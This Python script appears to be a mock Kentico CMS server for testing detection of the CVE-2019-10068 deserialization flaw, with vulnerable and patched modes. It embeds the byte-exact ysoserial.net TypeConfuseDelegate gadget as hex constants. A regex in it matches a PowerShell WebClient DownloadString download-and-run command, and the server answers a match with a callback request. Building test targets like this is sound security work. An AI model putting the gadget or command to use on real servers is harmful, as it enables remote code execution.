#!/usr/bin/env python3
"""Kentico CMS Staging SyncServer mock — CVE-2019-10068.

Vuln mode emulates the unauthenticated SoapFormatter sink behind
POST /CMSPages/Staging/SyncServer.asmx/ProcessSynchronizationTaskData
(form field `stagingTaskData`):
  * a SOAP object from an unknown `clr/nsassem/<ns>/<assembly>` → 500 ASMX error
    with the SerializationException naming that assembly (as SoapFormatter does);
  * the WindowsIdentity bridge whose `actor` claim is the byte-exact
    TypeConfuseDelegate gadget → the gadget's Process.Start argument string is
    "executed": only `/c powershell -nop -c (New-Object Net.WebClient)
    .DownloadString('http://...')` is honoured,
    as one GET to that URL (the OOB callback), then the 500 InvalidCastException
    a real server returns;
  * anything that is not XML → 500 XmlException (no echo of the input).
Patched mode (hotfix 12.0.15+) refuses before deserializing: same 500 shape,
no reflection, no callback.
"""
import base64, os, re, threading, urllib.parse, urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from mocklib import serve

VULN_MODE = os.environ.get("KENTICO_MODE", "patched") == "vuln"
PATH = "/CMSPages/Staging/SyncServer.asmx/ProcessSynchronizationTaskData"

# TypeConfuseDelegate skeleton around the Process.Start argument string.
# Same constants as the feed, so this check alone cannot catch a wrong gadget:
# the skeleton was checked independently (NRBF parse, byte-equal to the public
# ysoserial.net payload) during review of the feed.
GADGET_PREFIX = bytes.fromhex("0001000000ffffffff01000000000000000c020000004953797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038390501000000840153797374656d2e436f6c6c656374696f6e732e47656e657269632e536f7274656453657460315b5b53797374656d2e537472696e672c206d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d5d0400000005436f756e7408436f6d70617265720756657273696f6e054974656d7300030006088d0153797374656d2e436f6c6c656374696f6e732e47656e657269632e436f6d70617269736f6e436f6d706172657260315b5b53797374656d2e537472696e672c206d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d5d080200000002000000090300000002000000090400000004030000008d0153797374656d2e436f6c6c656374696f6e732e47656e657269632e436f6d70617269736f6e436f6d706172657260315b5b53797374656d2e537472696e672c206d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d5d010000000b5f636f6d70617269736f6e032253797374656d2e44656c656761746553657269616c697a6174696f6e486f6c64657209050000001104000000020000000606000000")
GADGET_SUFFIX = bytes.fromhex("060700000003636d6404050000002253797374656d2e44656c656761746553657269616c697a6174696f6e486f6c646572030000000844656c6567617465076d6574686f6430076d6574686f64310303033053797374656d2e44656c656761746553657269616c697a6174696f6e486f6c6465722b44656c6567617465456e7472792f53797374656d2e5265666c656374696f6e2e4d656d626572496e666f53657269616c697a6174696f6e486f6c6465722f53797374656d2e5265666c656374696f6e2e4d656d626572496e666f53657269616c697a6174696f6e486f6c64657209080000000909000000090a00000004080000003053797374656d2e44656c656761746553657269616c697a6174696f6e486f6c6465722b44656c6567617465456e74727907000000047479706508617373656d626c79067461726765741274617267657454797065417373656d626c790e746172676574547970654e616d650a6d6574686f644e616d650d64656c6567617465456e747279010102010101033053797374656d2e44656c656761746553657269616c697a6174696f6e486f6c6465722b44656c6567617465456e747279060b000000b00253797374656d2e46756e6360335b5b53797374656d2e537472696e672c206d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d2c5b53797374656d2e537472696e672c206d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d2c5b53797374656d2e446961676e6f73746963732e50726f636573732c2053797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d5d060c0000004b6d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038390a060d0000004953797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d62373761356335363139333465303839060e0000001a53797374656d2e446961676e6f73746963732e50726f63657373060f000000055374617274091000000004090000002f53797374656d2e5265666c656374696f6e2e4d656d626572496e666f53657269616c697a6174696f6e486f6c64657207000000044e616d650c417373656d626c794e616d6509436c6173734e616d65095369676e61747572650a5369676e6174757265320a4d656d626572547970651047656e65726963417267756d656e747301010101010003080d53797374656d2e547970655b5d090f000000090d000000090e00000006140000003e53797374656d2e446961676e6f73746963732e50726f636573732053746172742853797374656d2e537472696e672c2053797374656d2e537472696e672906150000003e53797374656d2e446961676e6f73746963732e50726f636573732053746172742853797374656d2e537472696e672c2053797374656d2e537472696e6729080000000a010a00000009000000061600000007436f6d70617265090c00000006180000000d53797374656d2e537472696e6706190000002b496e74333220436f6d706172652853797374656d2e537472696e672c2053797374656d2e537472696e6729061a0000003253797374656d2e496e74333220436f6d706172652853797374656d2e537472696e672c2053797374656d2e537472696e6729080000000a011000000008000000061b0000007153797374656d2e436f6d70617269736f6e60315b5b53797374656d2e537472696e672c206d73636f726c69622c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d623737613563353631393334653038395d5d090c0000000a090c000000091800000009160000000a0b")

ASSEMBLY_RE = re.compile(r'xmlns:a1="http://schemas\.microsoft\.com/clr/nsassem/[^/"]+/([^",]+)')
ACTOR_RE = re.compile(r"<System\.Security\.ClaimsIdentity\.actor[^>]*>([A-Za-z0-9+/=]+)</", re.S)
CMD_RE = re.compile(r"^/c powershell -nop -c \(New-Object Net\.WebClient\)\.DownloadString\('(http://[A-Za-z0-9.:\-]+/[A-Za-z0-9\-]+)'\)$")

ASMX_FAIL = "System.Web.Services.Protocols.SoapException: Server was unable to process request. ---> "


def gadget_args(blob):
    """Return the Process.Start argument string if blob is the exact gadget."""
    if not (blob.startswith(GADGET_PREFIX) and blob.endswith(GADGET_SUFFIX)):
        return None
    mid = blob[len(GADGET_PREFIX):len(blob) - len(GADGET_SUFFIX)]
    n, shift, i = 0, 0, 0
    while i < len(mid):            # LengthPrefixedString 7-bit varint
        b = mid[i]; i += 1
        n |= (b & 0x7F) << shift; shift += 7
        if not b & 0x80:
            break
    s = mid[i:]
    return s.decode("utf-8", "replace") if len(s) == n else None


def callback(url):
    def _go():
        try:
            urllib.request.urlopen(url, timeout=5)
        except Exception:
            pass
    threading.Thread(target=_go, daemon=True).start()


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args): pass

    def _send(self, code, body, ct="text/plain; charset=utf-8"):
        if isinstance(body, str): body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ct)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self._send(200, "<html><head><title>Kentico</title></head><body>Kentico CMS 12.0</body></html>", "text/html")

    def do_POST(self):
        if self.path.split("?")[0] != PATH:
            self._send(404, "Not found")
            return
        length = int(self.headers.get("Content-Length", 0) or 0)
        form = urllib.parse.parse_qs(self.rfile.read(length).decode("utf-8", "replace"))
        data = form.get("stagingTaskData", [""])[0]

        if not VULN_MODE:
            self._send(500, ASMX_FAIL + "System.Exception: Staging service is not enabled or the request is not authenticated.")
            return

        if not data.lstrip().startswith("<"):
            self._send(500, ASMX_FAIL + "System.Xml.XmlException: Data at the root level is invalid. Line 1, position 1.")
            return

        actor = ACTOR_RE.search(data)
        if "WindowsIdentity" in data and actor:
            try:
                args = gadget_args(base64.b64decode(actor.group(1)))
            except Exception:
                args = None
            if args is not None:
                m = CMD_RE.match(args)
                if m:
                    callback(m.group(1))
            self._send(500, ASMX_FAIL + "System.InvalidCastException: Unable to cast object of type "
                       "'System.Security.Principal.WindowsIdentity' to type 'CMS.Synchronization.StagingTaskData'.")
            return

        asm = ASSEMBLY_RE.search(data)
        if asm and asm.group(1) not in ("mscorlib", "System"):
            self._send(500, ASMX_FAIL + "System.Runtime.Serialization.SerializationException: "
                       "Unable to find assembly '%s'." % asm.group(1))
            return

        self._send(500, ASMX_FAIL + "System.Runtime.Serialization.SerializationException: Parse Error.")


if __name__ == "__main__":
    serve(Handler, HTTPServer)
